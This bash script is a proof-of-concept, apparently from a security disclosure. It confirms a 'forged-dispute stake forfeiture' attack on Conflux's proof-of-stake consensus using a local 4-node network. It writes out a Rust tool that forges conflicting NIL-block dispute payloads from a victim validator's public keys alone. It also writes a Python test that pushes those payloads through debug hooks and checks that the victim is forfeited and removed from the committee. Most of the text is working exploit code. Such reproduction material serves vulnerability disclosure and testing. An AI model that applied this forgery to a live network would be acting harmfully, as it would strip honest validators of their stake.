#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE10.
#
# EVIDENCE FROM RACE9:
#   dispute COMMITTED at attempt 81, 57 deduped proposals from node3 only.
#   node3 (the only force-proposed node) was NOT slashed  -> proposal dedup works.
#   node1 (NEVER force-proposed) WAS slashed              -> the contamination is
#   NOT proposal equivocation. The only hook that touched node1 was
#   test_posForceVoteProposal, and RACE9 forced EVERY node to vote for the
#   highest-round chosen proposal of SOME OTHER node. That conflicts with the
#   node's own honest vote at the same round = REAL vote equivocation.
#
# RACE10:
#   * force-vote ONLY each node's OWN chosen proposal (identical to its honest
#     vote -> cannot equivocate), deduped per (node, hash), and never a second
#     hash at a round already voted
#   * everything else from RACE9 kept: single submitter, one proposal per round
#     forever, wide progressively widening window, voting never stopped
#   * attribution: victim + BOTH uninvolved validators must be unchanged
#
# Env:
#   POC_NO_FORCE_VOTE=1  -> disable force-vote entirely (pure honest consensus)
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE10 (own-chosen force-vote, clean attribution)"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
  if command -v uv >/dev/null; then
    uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
  else
    pip install -r dev-support/requirements.txt
  fi
fi

echo "[4/6] Rust helper (JSON address + payload)..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE10)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC with its CIP-173 negative control. THIS run
  proves the same payload lands and commits in a real 4-node network. Delivery
  uses test_posForcePropose: it substitutes the SUBMISSION CHANNEL only.

WHY OWN-CHOSEN FORCE-VOTE (evidence: RACE9)
  RACE9 forced every node to vote for the highest-round chosen proposal of
  SOME OTHER node. node1 — which was never force-proposed — was still slashed.
  A forced vote for a foreign block conflicts with that node's own honest vote
  at the same round: two different votes, same author, same round = REAL
  equivocation, which the protocol correctly punishes.
  Here each node is only ever asked to vote for ITS OWN chosen proposal, which
  is byte-identical to the vote it would cast honestly, so no conflict exists.
"""
import os, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

NO_FV = os.environ.get("POC_NO_FORCE_VOTE", "0") == "1"
HARNESS = "RACE10 (own-chosen force-vote)" + (" [force-vote DISABLED]" if NO_FV else "")


class PoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()      # 4 nodes, default config => CIP-173 inert

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return PoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    submitter = nodes[3]                 # NOT the victim; only node ever forced to propose

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).")
    print(f"       submitter = node{submitter.index}; victim = node0;")
    print("       node1/node2 are never asked to propose.", flush=True)
    print("       force-vote: each node votes ONLY for its OWN chosen proposal.", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"]})
    print(f"\nregistered validators: {len(victims)}   payload epoch: {epoch}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def role(i):
        return "victim" if i == 0 else ("submitter" if i == submitter.index else "uninvolved")

    def show(tag, snap):
        print(f"\n{tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. [{role(v['i']):<10}] "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee()
    print(f"\ncommittee members={len(cb['nodes'])} total_power={int(cb['totalVotingPower'],0)} "
          f"quorum={int(cb.get('quorumVotingPower','0x0'),0)}")
    print(f"\npos_status: {json.dumps(client.pos_status())}", flush=True)
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    tried = set()          # rounds already proposed by the submitter (permanent)
    vote_done = set()      # (node, hash) already force-voted
    vote_round = {}        # (node, round) -> hash, so we never switch hash mid-round
    fv_count = {n.index: 0 for n in nodes}
    ok = err = 0
    samples = []

    def sweep(max_attempts=150):
        nonlocal ok, err
        window = 12
        for attempt in range(max_attempts):
            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            for n in nodes:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    by_round.setdefault(int(c["round"], 16), c["hash"])
            if not by_round:
                pytest.fail(f"cannot derive any parent block; raw={blocks}")

            h = max(by_round)
            parent = by_round[h]
            if attempt and attempt % 25 == 0:
                window = min(window + 12, 60)
            targets = [r for r in range(h, h + 1 + window) if r not in tried]

            if attempt == 0:
                print(f"  tree rounds={sorted(by_round)} parent={parent[:16]}.. "
                      f"window={window} targets={targets}", flush=True)

            for r in targets:
                tried.add(r)                     # ONE proposal per round, forever
                try:
                    submitter.test_posForcePropose(hex(r), parent, [v0["payload"]])
                    ok += 1
                except Exception as e:
                    err += 1
                    if len(samples) < 5:
                        samples.append(f"r={r}: {type(e).__name__}: {e}")

            # OWN-CHOSEN force-vote: identical to the node's honest vote, so it
            # cannot create vote equivocation. Never a second hash at one round.
            if not NO_FV:
                for n in nodes:
                    c = chosen(n)
                    if not (isinstance(c, dict) and "hash" in c and "round" in c):
                        continue
                    bh, br = c["hash"], int(c["round"], 16)
                    rk = (n.index, br)
                    if rk in vote_round and vote_round[rk] != bh:
                        continue                 # would conflict with our own earlier vote
                    if (n.index, bh) in vote_done:
                        continue
                    try:
                        n.test_posForceVoteProposal(bh)
                        vote_done.add((n.index, bh))
                        vote_round[rk] = bh
                        fv_count[n.index] += 1
                    except Exception:
                        pass

            client.generate_empty_blocks(2)
            if avail(v0["addr"]) == 0:
                return True, attempt + 1
            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"rounds_tried={len(tried)} tree_h={h} window={window}", flush=True)
            time.sleep(0.15)
        return False, max_attempts

    banner("ATTACK — forged dispute against node0 (public keys only)")
    print(f"  victim = node0 {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, att = sweep()

    print(f"\nforce_propose OK={ok} ERR={err}  attempts={att}")
    for s in samples:
        print(f"  ERR: {s}")
    print(f"  distinct rounds proposed by submitter = {len(tried)} "
          f"(max round tried = {max(tried) if tried else None})")
    print(f"  own-chosen force-votes per node: {fv_count}")
    print("  NOTE: the submitter signs at most ONE block per round, and every node")
    print("        only ever re-votes for its OWN chosen block. Neither can create")
    print("        equivocation. The victim signs nothing.")
    assert landed, "dispute never committed — read OK/ERR and rounds tried above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER — attribution check")
    after = snapshot(); show("accounts:", after)
    print("\nNOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("      maturity. The forfeit shows as availableVotes=0 plus")
    print("      exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)

    assert avail(v0["addr"]) == 0, "victim must be forfeited"
    for v in victims:
        if v["i"] in (0, submitter.index):
            continue
        assert int(after[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on uninvolved node{v['i']} — attribution not clean"
    print("\nattribution: victim forfeited; BOTH uninvolved validators unchanged.", flush=True)

    sub = victims[submitter.index]
    sub_changed = int(after[sub["addr"]]["availableVotes"], 0) != \
                  int(before[sub["addr"]]["availableVotes"], 0)
    print(f"submitter (node{submitter.index}) changed: {sub_changed}")
    if sub_changed:
        print("  DISCLOSURE: the submitter was slashed for REAL equivocation of its")
        print("  own (its honest proposal vs the forced one at the same round). That")
        print("  is protocol-correct punishment and a debug-hook artifact, NOT the")
        print("  fabricated evidence: the victim's payload addresses node0 only.")
    else:
        print("  submitter untouched — no equivocation artifact in this run.")

    banner("IMPACT — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False
    deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\nvictim present in committee: {present}")
    print("  (total_power is context only; it is NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"

    banner("RESULT")
    print("  Forged NIL-block dispute committed on a live 4-node network.")
    print("  Victim forfeited; both uninvolved validators unchanged; victim excluded")
    print("  from the next-term committee.")
    print("  Boundary: the PoS unlock signal is suppressed. Effects on funds held")
    print("            by the PoW staking contract are out of scope here.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
  --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
exit "$RC"
